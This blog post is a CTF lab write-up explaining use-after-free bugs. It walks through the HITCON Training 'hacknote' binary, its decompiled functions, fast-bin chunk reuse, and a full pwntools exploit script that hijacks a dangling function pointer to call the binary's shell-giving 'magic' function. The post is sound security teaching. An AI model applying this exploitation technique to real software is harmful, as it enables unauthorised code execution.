---
title: "Use-After-Free in HITCON Training Lab 10: hacknote"
description: ""
pubDatetime: 2026-02-20 15:21:23
tags: ["Heap","Pwn","UAF"]
categories: ["Heap"]
---

## How use-after-free works

A use-after-free occurs when a program accesses memory after releasing it. What happens next depends on the pointer and the contents of the block.

- If the pointer was set to `NULL`, dereferencing it will typically crash the program.
- If the pointer was left unchanged and nothing has overwritten the block, **the program may appear to work normally**.
- If the pointer was left unchanged but something has overwritten the block, **the next access can produce surprising results**.

> The last two cases are what we usually mean by use-after-free. A pointer that still refers to released memory is a **dangling pointer**.



## A small example

> You can run this example on Ubuntu 16.

```c
#include <stdio.h>
#include <stdlib.h>
typedef struct name {
  char *myname;
  void (*func)(char *str);
} NAME;
void myprint(char *str) { printf("%s\n", str); }
void printmyname() { printf("call print my name\n"); }
int main() {
  NAME *a;
  a = (NAME *)malloc(sizeof(struct name));
  a->func = myprint;
  a->myname = "I can also use it";
  a->func("this is my function");

  // free without modify
  free(a);
  a->func("I can also use it");

  // free with modify
  a->func = printmyname;
  a->func("this is my function");

  // set NULL
  a = NULL;
  printf("this pogram will crash...\n");
  a->func("can not be printed...");
}
```

After I freed the object that `a` pointed to, I could still call `myprint` through it. I could even change the target to `printmyname`. The segmentation fault came only after I set `a` to null.

```c
free(a);
a->func("I can also use it");
// free with modify
a->func = printmyname;
a->func("this is my function");
```

The first call to `myprint()` still prints the string. Next, the program changes the function pointer in `func` to `printmyname()` and calls it. Although `printmyname()` takes no arguments, the call still passes `"this is my function"` to match the original `myprint()` signature. In this run, the new function prints its own message, “call print my name.”

```c
// set NULL
a = NULL;
printf("this pogram will crash...\n");
a->func("can not be printed...");
```

Finally, the program sets `a` to null and prints a message. This time we see only that message. Calling `func` never reaches `printmyname()`. The example shows why it matters to clear a structure pointer after freeing the object and what a dangling pointer can still do.



## Challenge – [HITCON Training, hacknote](https://github.com/ctf-wiki/ctf-challenges/tree/master/pwn/linux/user-mode/heap/use_after_free/hitcon-training-hacknote)

### Program analysis

#### Binary protections

```bash
zer0ptr@DESKTOP-65QJLFA:~/Pwn/UAF$ checksec hacknote
[*] '/home/zer0ptr/Pwn/UAF/hacknote'
    Arch:       i386-32-little      
    RELRO:      Partial RELRO       
    Stack:      Canary found        
    NX:         NX enabled
    PIE:        No PIE (0x8048000)  
    Stripped:   No
```

#### Static analysis

![](./images/uaf-hitcon-lab10/magic.png)

The binary includes a function named `magic`, which appears again in the challenge solution.

##### add_note()

The program supports up to five notes. Each has two fields, `void (*printnote)();` and `char *content;`. The function assigned to `printnote` prints the contents of the note.

Here’s the structure definition.

```c
struct note {
  void (*printnote)();
  char *content;
};
```

The following listing shows `add_note`.

```c
unsigned int add_note()
{
  note *v0; // ebx
  signed int i; // [esp+Ch] [ebp-1Ch]
  int size; // [esp+10h] [ebp-18h]
  char buf; // [esp+14h] [ebp-14h]
  unsigned int v5; // [esp+1Ch] [ebp-Ch]

  v5 = __readgsdword(0x14u);
  if ( count <= 5 )
  {
    for ( i = 0; i <= 4; ++i )
    {
      if ( !notelist[i] )
      {
        notelist[i] = malloc(8u);
        if ( !notelist[i] )
        {
          puts("Alloca Error");
          exit(-1);
        }
        notelist[i]->put = print_note_content;
        printf("Note size :");
        read(0, &buf, 8u);
        size = atoi(&buf);
        v0 = notelist[i];
        v0->content = malloc(size);
        if ( !notelist[i]->content )
        {
          puts("Alloca Error");
          exit(-1);
        }
        printf("Content :");
        read(0, notelist[i]->content, size);
        puts("Success !");
        ++count;
        return __readgsdword(0x14u) ^ v5;
      }
    }
  }
  else
  {
    puts("Full");
  }
  return __readgsdword(0x14u) ^ v5;
}
```

If the slot at `notelist + i` is empty, the program allocates an 8-byte chunk, checks the result, and stores a pointer to `print_note_content()`.

```c
int __cdecl print_note_content(int a1)
{
  return puts(*(const char **)(a1 + 4));
}
```

`print_note_content()` prints the value referenced at offset 4 from `a1`. The program reads `buf`, converts it to a size, and stores the result of allocating that many bytes at `v0 + 4`.

> The `read` call stores the input at `*((void **)*(&notelist + i) + 1)`. This read does not overflow the buffer.

##### print_note()

`print_note` takes an index and prints the corresponding note.

```c
unsigned int print_note()
{
  int v1; // [esp+4h] [ebp-14h]
  char buf; // [esp+8h] [ebp-10h]
  unsigned int v3; // [esp+Ch] [ebp-Ch]

  v3 = __readgsdword(0x14u);
  printf("Index :");
  read(0, &buf, 4u);
  v1 = atoi(&buf);
  if ( v1 < 0 || v1 >= count )
  {
    puts("Out of bound!");
    _exit(0);
  }
  if ( notelist[v1] )
    notelist[v1]->put(notelist[v1]);
  return __readgsdword(0x14u) ^ v3;
}
```

##### delete_note

`delete_note` frees the note at the given index but leaves the pointer in place. That’s the use-after-free bug.

```c
unsigned int del_note()
{
  int v1; // [esp+4h] [ebp-14h]
  char buf; // [esp+8h] [ebp-10h]
  unsigned int v3; // [esp+Ch] [ebp-Ch]

  v3 = __readgsdword(0x14u);
  printf("Index :");
  read(0, &buf, 4u);
  v1 = atoi(&buf);
  if ( v1 < 0 || v1 >= count )
  {
    puts("Out of bound!");
    _exit(0);
  }
  if ( notelist[v1] )
  {
    free(notelist[v1]->content);
    free(notelist[v1]);
    puts("Success");
  }
  return __readgsdword(0x14u) ^ v3;
}
```

1. It frees the content chunk referenced by `notelist+v1+1`.

2. It then frees the note chunk referenced by `notelist+v1`.
3. Neither pointer is cleared.

#### Dynamic debugging

[l140w4n9 – Linux Heap Overflows and Use-After-Free](https://www.bilibili.com/video/BV1L8411m7xW/?spm_id_from=333.337.search-card.all.click&vd_source=302a892bb778bc77294aa18fcca329b7)

#### Solving the challenge

> The goal is to reach `magic` through the dangling pointer. **If the note’s `printnote` field holds the address of `magic`, printing the note will call `magic`.**

Let’s look at how a note is allocated.

1. The program allocates 8 bytes for the `printnote` and `content` pointers.
2. It then allocates a separate buffer of the requested size for the contents.

![](./images/uaf-hitcon-lab10/uaf_exp.png)

##### Details

- Create `note0` with 16 bytes of content. The content buffer just needs to fall into a different bin from the note structure.
- Create `note1` with another 16-byte content buffer for the same reason.
- Delete `note0`.
- Delete `note1`.
- The list in the 16-byte fast bin is now `note1 → note0`.
- Create `note2` with 8 bytes of content. Fast bins are LIFO, so the structure reuses the chunk that held `note1`, the last note freed.
- Its content buffer therefore reuses the old `note0` chunk.
- In this lab, writing the address of `magic` into the content of `note2` changes what the stale `note0` pointer sees. Printing `note0` now calls `magic`.

#### EXP

```python
# -*- coding: utf-8 -*-
from pwn import *
r = process('./hacknote')

def addnote(size, content):
    r.recvuntil(b":")
    r.sendline(b"1")
    r.recvuntil(b":")
    r.sendline(str(size).encode())
    r.recvuntil(b":")
    r.sendline(content)

def delnote(idx):
    r.recvuntil(b":")
    r.sendline(b"2")
    r.recvuntil(b":")
    r.sendline(str(idx).encode())

def printnote(idx):
    r.recvuntil(b":")
    r.sendline(b"3")
    r.recvuntil(b":")
    r.sendline(str(idx).encode())

magic = 0x08048986

addnote(16, b"aaaa") # add note 0
addnote(16, b"ddaa") # add note 1

delnote(0) # delete note 0
delnote(1) # delete note 1

addnote(8, p32(magic)) # add note 2
printnote(0) # print note 0

r.interactive()
```

![](./images/uaf-hitcon-lab10/getshell.png)



## References

- CTF-Wiki
  - [Use After Free](https://ctf-wiki.org/pwn/linux/user-mode/heap/ptmalloc2/use-after-free/#_3)
- CSDN
  - [Use-After-Free in Plain English](https://blog.csdn.net/qq_41202237/article/details/108797478)
  - [Pwn – Understanding Use-After-Free](https://blog.csdn.net/m0_57836225/article/details/143894272)
  
- CNBLOGS

  - [BUUCTF Practice Notes – hitcontraining_uaf](https://www.cnblogs.com/happynoy/p/16276285.html)
  - [UAF——use after free](https://www.cnblogs.com/welkinchan/p/12212989.html)
- Blogs
  - [Use-After-Free in hitcontraining_uaf](https://yufeiyu33.github.io/posts/41088.html)
  - [Challenge Notes – HITCON Training Lab 10, hacknote](https://yyyffff.github.io/2025/08/02/%E4%B8%80%E4%BA%9B%E9%A2%98%E7%9B%AE%E8%AE%B0%E5%BD%95/)
  - [Use After Free](https://c1oudfl0w0.github.io/blog/2025/03/02/Use-After-Free/#%E5%88%A9%E7%94%A8%E5%88%86%E6%9E%90)
  - [Pwn Study Notes 22 – Use-After-Free](https://darkwing.moe/2019/06/25/Pwn%E5%AD%A6%E4%B9%A0%E7%AC%94%E8%AE%B022-Use-After-Free/)
  - [Introduction to Pwn 15 – Use-After-Free on the Heap](https://tangzichengcc.github.io/pwn%E5%85%A5%E9%97%A8-15-%E5%A0%86%E5%88%A9%E7%94%A8%E4%B9%8BUse-After-Free/)
- Xianzhi
  - [HITCON Training Lab 10 – Analyzing a Use-After-Free](https://xz.aliyun.com/news/6742)
  - [A Closer Look at Heap Use-After-Free](https://xz.aliyun.com/news/13928)
  - [Binary Security Notes 11.1 – Use-After-Free](https://binhack.readthedocs.io/zh/latest/heap/uaf.html)

- Bilibili
  - [Linux Heap Overflows and Use-After-Free](https://www.bilibili.com/video/BV1L8411m7xW/?spm_id_from=333.337.search-card.all.click&vd_source=302a892bb778bc77294aa18fcca329b7)
